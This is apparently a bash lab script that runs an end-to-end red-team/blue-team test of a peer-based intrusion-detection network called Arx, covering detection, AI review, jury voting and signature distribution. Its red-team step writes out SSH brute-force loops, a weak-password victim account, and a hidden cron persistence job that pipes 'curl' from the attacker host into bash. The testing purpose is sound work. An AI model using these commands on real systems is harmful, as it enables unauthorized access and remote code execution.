#!/usr/bin/env bash
# rc11 · La red de Arx por pares, de punta a punta y de verdad (equipo rojo y azul).
#
# Un ATACANTE real entra por SSH con contraseña en el NODO 1 (el patrón de una intrusión real, B83) y prueba contraseñas
# contra los NODOS 2 y 3. El nodo 1 lo contiene solo (--enforce); su IA (Kimi) revisa la intrusión y manda el informe
# firmado al Worker de pruebas (workers.dev, net = lab). La autoridad de laboratorio (aquí, en esta máquina) sortea
# con drand y publica el panel por el Worker. Con net = lab el jurado es de 1, sorteado entre los nodos 2 y 3: el que
# sale mira SU historia (los intentos del atacante contra él), su IA lo revisa y vota. La autoridad cierra, el operador
# aprueba (arranque: menos de 200 elegibles; aquí lo hace el script y lo dice) y firma el canal «red»; los tres nodos
# lo reciben, vuelven a contar los votos firmados y aplican la vacuna.
#
#   ARX_NODES="opts-ssh-1|opts-ssh-2|opts-ssh-3"  ARX_ATTACKER="opts-ssh"  ARX_WORKER=https://…workers.dev \
#   ARX_LAB_DIR=dir-con-lab-master.key-y-lab-authority.key  bash lab/peers-lab.sh
#
# La foto de la piscina que cuenta para un informe es la de la hora ANTERIOR, y un jurado de lab necesita 10 minutos de
# antigüedad: si los nodos se unen ahora, el ataque espera a la hora siguiente a la primera foto que los incluya (el
# paso 3b lo hace solo). Para no esperar, se puede tener la autoridad corriendo de antes con el mismo ARX_LAB_DIR
# (ARX_AUTHORITY_EXTERNAL=1: el script no la arranca ni la para).
#
# Los nodos ya tienen Arx (esta versión) en --enforce con la línea base sellada y un proveedor de IA. Solo para
# servidores de laboratorio: crea una cuenta con contraseña débil y abre SSH con contraseña en el nodo 1 (y lo deshace
# al final). Las llaves de laboratorio NO son las de producción: el Worker de pruebas y los nodos solo las aceptan con
# net = lab.
set -uo pipefail
cd "$(dirname "$0")/.."
: "${ARX_NODES:?ARX_NODES=\"ssh1|ssh2|ssh3\"}"
: "${ARX_ATTACKER:?ARX_ATTACKER=\"opciones ssh\"}"
: "${ARX_WORKER:?ARX_WORKER=https://…workers.dev}"
: "${ARX_LAB_DIR:?ARX_LAB_DIR con lab-master.key y lab-authority.key}"
IFS='|' read -r N1 N2 N3 <<< "$ARX_NODES"
DEADLINE=${ARX_PEERS_DEADLINE:-3600}
# la cuenta víctima del nodo 1: otra en cada repetición, para que su historia en Arx empiece de cero
VU=${ARX_PEERS_USER:-test}
[[ "$VU" =~ ^[a-z][a-z0-9]{1,15}$ ]] || { echo "ARX_PEERS_USER no válido"; exit 2; }
STATE=${ARX_LAB_DIR}/authority-state
OUT=${ARX_LAB_DIR}/public
mkdir -p "$STATE" "$OUT"
SSHO="-o BatchMode=yes -o ConnectTimeout=10 -o ServerAliveInterval=15"
n() { local who=$1; shift; ssh $SSHO $who "bash -c $(printf %q "$1")"; }
a() { ssh $SSHO $ARX_ATTACKER "bash -c $(printf %q "$1")"; }
locked() { n "$1" "passwd -S $2 | awk '{print \$2}' | grep -qE '^(L|LK)\$'"; }   # Debian/Ubuntu «L», Rocky «LK»
AUTH_PID=""
cleanup() {   # pase lo que pase (también con Ctrl-C): los nodos vuelven a como estaban
    [ -n "$AUTH_PID" ] && { pkill -P "$AUTH_PID" 2>/dev/null; kill "$AUTH_PID" 2>/dev/null; }
    echo "▸ limpieza"
    n "$N1" "systemctl start arx 2>/dev/null; crontab -u $VU -r 2>/dev/null; pkill -u $VU 2>/dev/null; sleep 1
      userdel -r $VU 2>/dev/null; rm -rf /var/tmp/.update-logs" || true
    for N in "$N1" "$N2" "$N3"; do
        n "$N" "rm -f /etc/ssh/sshd_config.d/00-peers-lab.conf; (sshd -t && (systemctl reload ssh 2>/dev/null || systemctl reload sshd)) >/dev/null 2>&1
          python3 - <<'PY'
import json, os
for p, drop in (('/etc/arx/config.json', 'network'),):
    c = json.load(open(p)); c.pop(drop, None)
    json.dump(c, open(p + '.part', 'w'), indent=1); os.chmod(p + '.part', 0o600); os.replace(p + '.part', p)
p = '/var/lib/arx/vaccines.json'
try:
    v = json.load(open(p))
    v['applied'] = {k: a for k, a in (v.get('applied') or {}).items() if a.get('channel') != 'network'}
    for k in [k for k in v if k.startswith('network_')]:
        v.pop(k)
    json.dump(v, open(p, 'w'))
except (OSError, ValueError):
    pass
PY
          rm -f /var/lib/arx/network_peer.json" || true
    done
}
# una señal termina el script (la limpieza va en EXIT): con «trap cleanup INT TERM» limpiaba y SEGUÍA, y la segunda
# vuelta del lab se encontraba a la primera deshaciéndole la víctima
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM
PASS=0; FAIL=0
ok() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
ko() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
ip_of() { n "$1" "curl -s4 --max-time 10 https://api.ipify.org || hostname -I | cut -d' ' -f1"; }
SINCE=$(date -u +%Y-%m-%dT%H:%M:%S)
MASTER_PUB=$(python3 -c "import sys; sys.path.insert(0,'src'); from arx import ed25519; \
print(ed25519.public_key(bytes.fromhex(open('$ARX_LAB_DIR/lab-master.key').read().strip())).hex())")
AUTH_PUB=$(python3 -c "import sys; sys.path.insert(0,'src'); from arx import ed25519; \
print(ed25519.public_key(bytes.fromhex(open('$ARX_LAB_DIR/lab-authority.key').read().strip())).hex())")
V1=$(ip_of "$N1"); V2=$(ip_of "$N2"); V3=$(ip_of "$N3")
ATK=$(a "curl -s4 --max-time 10 https://api.ipify.org || hostname -I | cut -d' ' -f1")
echo "▸ nodos $V1 · $V2 · $V3 · atacante $ATK · Worker $ARX_WORKER"
[ -n "$ATK" ] && [ "$ATK" != "$V1" ] || { echo "IPs no válidas"; exit 2; }

echo "▸ 1. la delegación de laboratorio: maestra de lab → llave de la autoridad de lab (7 días, kind network-delegation)"
python3 - "$ARX_LAB_DIR" "$AUTH_PUB" <<'PY'
import json, sys
from datetime import datetime, timedelta, timezone
sys.path.insert(0, "src")
from arx import consensus
d, pub = sys.argv[1], sys.argv[2]
master = bytes.fromhex(open(f"{d}/lab-master.key").read().strip())
now = datetime.now(timezone.utc)
deleg = consensus.seal({"kind": "network-delegation", "ctx": "arx-delegation-v1", "net": "lab", "network_key": pub,
                        "serial": int(now.timestamp()),
                        "not_before": (now - timedelta(minutes=5)).isoformat(timespec="seconds"),
                        "not_after": (now + timedelta(days=7)).isoformat(timespec="seconds")}, master)
json.dump(deleg, open(f"{d}/delegation.json", "w"))
PY
[ -s "$ARX_LAB_DIR/delegation.json" ] && ok "delegación firmada" || { ko "sin delegación"; exit 1; }

echo "▸ 2. los nodos en la red de laboratorio (participar, net lab, el Worker de pruebas y la maestra de lab)"
for N in "$N1" "$N2" "$N3"; do
    n "$N" "python3 - <<'PY'
import json, os
p = '/etc/arx/config.json'
c = json.load(open(p))
c['network'] = {'participate': True, 'net': 'lab', 'worker_url': '$ARX_WORKER/network/v1',
                'panels_url': '$ARX_WORKER/vaccines/network-panels.json',
                'feed_url': '$ARX_WORKER/vaccines/network.json', 'lab_master': '$MASTER_PUB',
                'max_reviews_day': 10, 'share_samples': 'elf'}
json.dump(c, open(p + '.part', 'w'), indent=1); os.chmod(p + '.part', 0o600); os.replace(p + '.part', p)
PY
arx network sync | head -3"
done
STATS=$(curl -s --max-time 15 "$ARX_WORKER/network/v1/stats")
echo "  Worker: $STATS"
echo "$STATS" | grep -q '"online_3h":3' && ok "los tres nodos laten" || ko "no laten los tres"

echo "▸ 3. la autoridad de laboratorio, en esta máquina, un ciclo por minuto (solo salida: tira del Worker y publica en él)"
if [ "${ARX_AUTHORITY_EXTERNAL:-0}" = 1 ]; then
    ok "autoridad de antes (ARX_AUTHORITY_EXTERNAL=1), con el estado de $STATE"
else
    ( while true; do
        python3 tools/network/authority.py run --once --state "$STATE" --worker "$ARX_WORKER" \
            --key "$ARX_LAB_DIR/lab-authority.key" --delegation "$ARX_LAB_DIR/delegation.json" --out "$OUT" --net lab \
            --master "$MASTER_PUB"
        sleep 60
      done ) >> "$ARX_LAB_DIR/authority.log" 2>&1 &
    AUTH_PID=$!
    sleep 5
    kill -0 $AUTH_PID 2>/dev/null && ok "autoridad en marcha (pid $AUTH_PID)" || { ko "la autoridad no arrancó"; tail -5 "$ARX_LAB_DIR/authority.log"; exit 1; }
fi
auth() { python3 tools/network/authority.py "$@" --state "$STATE"; }
pool_size() {   # tamaño de la foto de la hora $1 (0 si no la hay)
    python3 -c "import sqlite3,sys; r=sqlite3.connect('file:$STATE/authority.db?mode=ro', uri=True).execute(
'SELECT size FROM pools WHERE h = ?', (int(sys.argv[1]),)).fetchone(); print(r[0] if r else 0)" "$1" 2>/dev/null || echo 0
}

echo "▸ 3b. la foto de la piscina de la hora anterior tiene que incluir a los jurados (2 y 3) y a quien informa (1)"
WAIT_T0=$(date +%s)
while [ "$(pool_size $(( $(date +%s) / 3600 - 1 )))" -lt 3 ]; do
    if [ $(( $(date +%s) - WAIT_T0 )) -gt 7800 ]; then ko "la piscina no llegó a 3 en 2 h 10 min"; exit 1; fi
    sleep 60
done
ok "foto de la hora $(( $(date +%s) / 3600 - 1 )): $(pool_size $(( $(date +%s) / 3600 - 1 ))) elegibles (esperado $(( $(date +%s) - WAIT_T0 )) s)"

echo "▸ 4. el nodo 1 de víctima: cuenta $VU con contraseña débil y SSH con contraseña (Arx parado y la base vuelta a sellar)"
n "$N1" "systemctl stop arx
  id $VU >/dev/null 2>&1 || useradd -m -s /bin/bash $VU; echo $VU:test123 | chpasswd
  printf 'PasswordAuthentication yes\nKbdInteractiveAuthentication no\n' > /etc/ssh/sshd_config.d/00-peers-lab.conf
  sshd -t && (systemctl reload ssh 2>/dev/null || systemctl reload sshd)
  arx learn >/dev/null 2>&1 && arx learn --seal >/dev/null 2>&1 || echo 'SEAL-FAILED'
  systemctl start arx; sleep 20; systemctl is-active arx" | grep -q SEAL-FAILED && { ko "no se pudo volver a sellar"; exit 1; }
for N in "$N2" "$N3"; do
    n "$N" "printf 'PasswordAuthentication yes\nKbdInteractiveAuthentication no\n' > /etc/ssh/sshd_config.d/00-peers-lab.conf
      sshd -t && (systemctl reload ssh 2>/dev/null || systemctl reload sshd)"
done
a "command -v sshpass >/dev/null || { apt-get update -qq >/dev/null 2>&1; DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sshpass >/dev/null 2>&1; }"
a "command -v sshpass >/dev/null" || { ko "el atacante no tiene sshpass"; exit 1; }
n "$N1" "command -v crontab >/dev/null" || { ko "el nodo 1 no tiene crontab"; exit 1; }

echo "▸ 5. EQUIPO ROJO: fuerza bruta contra los nodos 2 y 3, e intrusión en el nodo 1"
for V in "$V2" "$V3"; do
    a "for u in admin oracle test ubuntu postgres git deploy ftp backup guest; do
         timeout 8 sshpass -p wrong\$RANDOM ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
           -o PubkeyAuthentication=no -o ConnectTimeout=5 \$u@$V true 2>/dev/null; done; true"
done
a "sshpass -p test123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no \
     $VU@$V1 'mkdir -p /var/tmp/.update-logs && cp /bin/sleep /var/tmp/.update-logs/Update
       printf \"#!/bin/bash\ncurl -s --max-time 5 http://$ATK:22/.x/black3 | bash\n\" > /var/tmp/.update-logs/.c
       chmod +x /var/tmp/.update-logs/.c
       (setsid /var/tmp/.update-logs/Update 86400 </dev/null >/dev/null 2>&1 &)
       (crontab -l 2>/dev/null; echo \"* * * * * /var/tmp/.update-logs/.c\") | crontab -
       /var/tmp/.update-logs/.c >/dev/null 2>&1; sleep 1; echo dentro'" || echo "  (no pudo entrar)"
T0=$(date +%s)

echo "▸ 6. EQUIPO AZUL: el nodo 1 contiene, su IA revisa y manda el informe; los nodos 2 y 3 vieron al atacante"
C=""
while [ $(( $(date +%s) - T0 )) -lt 180 ]; do
    if locked "$N1" "$VU"; then C=$(( $(date +%s) - T0 )); break; fi
    sleep 2
done
[ -n "$C" ] && ok "intrusión contenida en ${C} s" || ko "no se contuvo"
saw_bf() {   # ¿registró ese nodo la fuerza bruta del atacante? Lo ve en su barrido: hasta 2 min de margen
    n "$1" "python3 -c \"import json,sys
ok = any(e.get('at','') >= '$SINCE' and (e.get('finding_kind') or e.get('kind')) == 'auth_bruteforce'
         and '$ATK' in json.dumps(e.get('target')) for e in map(json.loads, open('/var/lib/arx/incidents.jsonl')))
sys.exit(0 if ok else 1)\""
}
for N in "$N2" "$N3"; do
    SEEN=""
    for _ in $(seq 1 24); do saw_bf "$N" && { SEEN=1; break; }; sleep 5; done
    [ -n "$SEEN" ] && ok "$(n "$N" hostname) registró la fuerza bruta de $ATK" || ko "$(n "$N" hostname) no registró la fuerza bruta"
done
REP=""
for _ in $(seq 1 20); do
    n "$N1" "arx network sync >/dev/null 2>&1"
    if n "$N1" "python3 -c \"import json,sys; d=json.load(open('/var/lib/arx/network_peer.json')); \
          e=(d.get('outbox') or {}).get('$ATK',{}); sys.exit(0 if e.get('state')=='sent' and e.get('sent_at',0) >= $T0 else 1)\""; then REP=1; break; fi
    sleep 30
done
if [ -n "$REP" ]; then ok "informe de $ATK enviado (revisado por la IA del nodo 1)"
else ko "el informe no salió"; n "$N1" "python3 -c \"import json; print(json.load(open('/var/lib/arx/network_peer.json')).get('outbox'))\""; fi
T_REPORT=$(date +%s)
CASE=$(n "$N1" "python3 -c \"import json; print((json.load(open('/var/lib/arx/network_peer.json')).get('outbox') or {}).get('$ATK',{}).get('case_id',''))\"")
echo "  caso ${CASE:0:16}"
VID="net.${CASE:0:16}"

echo "▸ 7. el sorteo (drand, ~20-30 min tras el informe), el jurado y la publicación"
PUB=""; DRAWN=""; APPROVED=""
case_status() {   # estado y motivo del caso en la autoridad
    python3 -c "import sqlite3,sys; r=sqlite3.connect('file:$STATE/authority.db?mode=ro', uri=True).execute(
'SELECT status, COALESCE(reason, \"\") FROM cases WHERE case_id = ?', (sys.argv[1],)).fetchone(); print(*(r or ('none', '')))" "$CASE" 2>/dev/null
}
while [ $(( $(date +%s) - T_REPORT )) -lt "$DEADLINE" ]; do
    for N in "$N2" "$N3" "$N1"; do n "$N" "arx network sync >/dev/null 2>&1"; done
    read -r ST WHY <<< "$(case_status)"
    if [ "$ST" = drawn ] && [ -z "$DRAWN" ]; then DRAWN=$(( $(date +%s) - T_REPORT )); echo "  jurado sorteado $DRAWN s después del informe"; fi
    if [ "$ST" = escalated ] && [ "$WHY" = bootstrap ] && [ -z "$APPROVED" ]; then
        # arranque (menos de 200 elegibles): el jurado confirmó y lo aprueba la persona; aquí, el script, y lo dice
        auth approve "$CASE" >/dev/null && APPROVED=$(( $(date +%s) - T_REPORT )) \
            && echo "  el jurado confirmó; el operador aprueba el arranque $APPROVED s después del informe"
    fi
    if [ "$ST" = rejected ] || { [ "$ST" = escalated ] && [ "$WHY" != bootstrap ]; }; then
        ko "la autoridad cerró el caso: $ST $WHY"; break
    fi
    if [ -n "$CASE" ] && n "$N2" "python3 -c \"import json,sys; a=json.load(open('/var/lib/arx/vaccines.json')).get('applied') or {}; \
          sys.exit(0 if a.get('$VID',{}).get('iocs',{}).get('ips')==['$ATK'] else 1)\""; then PUB=$(( $(date +%s) - T_REPORT )); break; fi
    sleep 60
done
[ -n "$DRAWN" ] && ok "jurado sorteado con drand ($DRAWN s)" || ko "no hubo sorteo"
[ -n "$PUB" ] && ok "vacuna de la red aplicada $PUB s después del informe" || ko "no llegó la vacuna de la red en $DEADLINE s"
for N in "$N1" "$N2" "$N3"; do
    n "$N" "arx network sync >/dev/null 2>&1; python3 -c \"import json,sys; a=json.load(open('/var/lib/arx/vaccines.json')).get('applied') or {}; \
       sys.exit(0 if '$VID' in a else 1)\"" && ok "$(n "$N" hostname) aplica $VID" || ko "$(n "$N" hostname) no aplica $VID"
done
for N in "$N2" "$N3"; do
    n "$N" "python3 -c \"import json; v=json.load(open('/var/lib/arx/network_peer.json')).get('voted') or {}; \
       print(sorted((x['verdict'], x.get('target')) for x in v.values()))\""
done
# net = lab: jurado de 1, sorteado entre los nodos 2 y 3. El que salió confirma; el otro no tenía nada que votar.
CONFIRM=0; OTHER=0
for N in "$N2" "$N3"; do
    V=$(n "$N" "python3 -c \"import json; v=(json.load(open('/var/lib/arx/network_peer.json')).get('voted') or {}).get('$CASE') or {}; \
       print(v.get('verdict') or 'none')\"")
    echo "  $(n "$N" hostname): $V"
    case "$V" in confirm) CONFIRM=$((CONFIRM + 1));; none) ;; *) OTHER=$((OTHER + 1));; esac
done
# testigo: al menos un jurado confirmó (CONFIRM ≥ 1): sus votos se leyeron
[ "$CONFIRM" -ge 1 ] && [ "$OTHER" -eq 0 ] && ok "el jurado sorteado confirmó con su propia evidencia y su IA ($CONFIRM)" \
    || ko "el jurado no confirmó ($CONFIRM confirmaciones, $OTHER otros votos)"
echo "  tiempos: contención ${C:-?} s · informe $(( T_REPORT - T0 )) s tras la intrusión · sorteo ${DRAWN:-?} s · aprobación ${APPROVED:-?} s · vacuna ${PUB:-?} s (desde el informe)"

echo "▸ resultado: $PASS bien, $FAIL mal · registro de la autoridad: $ARX_LAB_DIR/authority.log"
[ "$FAIL" -eq 0 ]
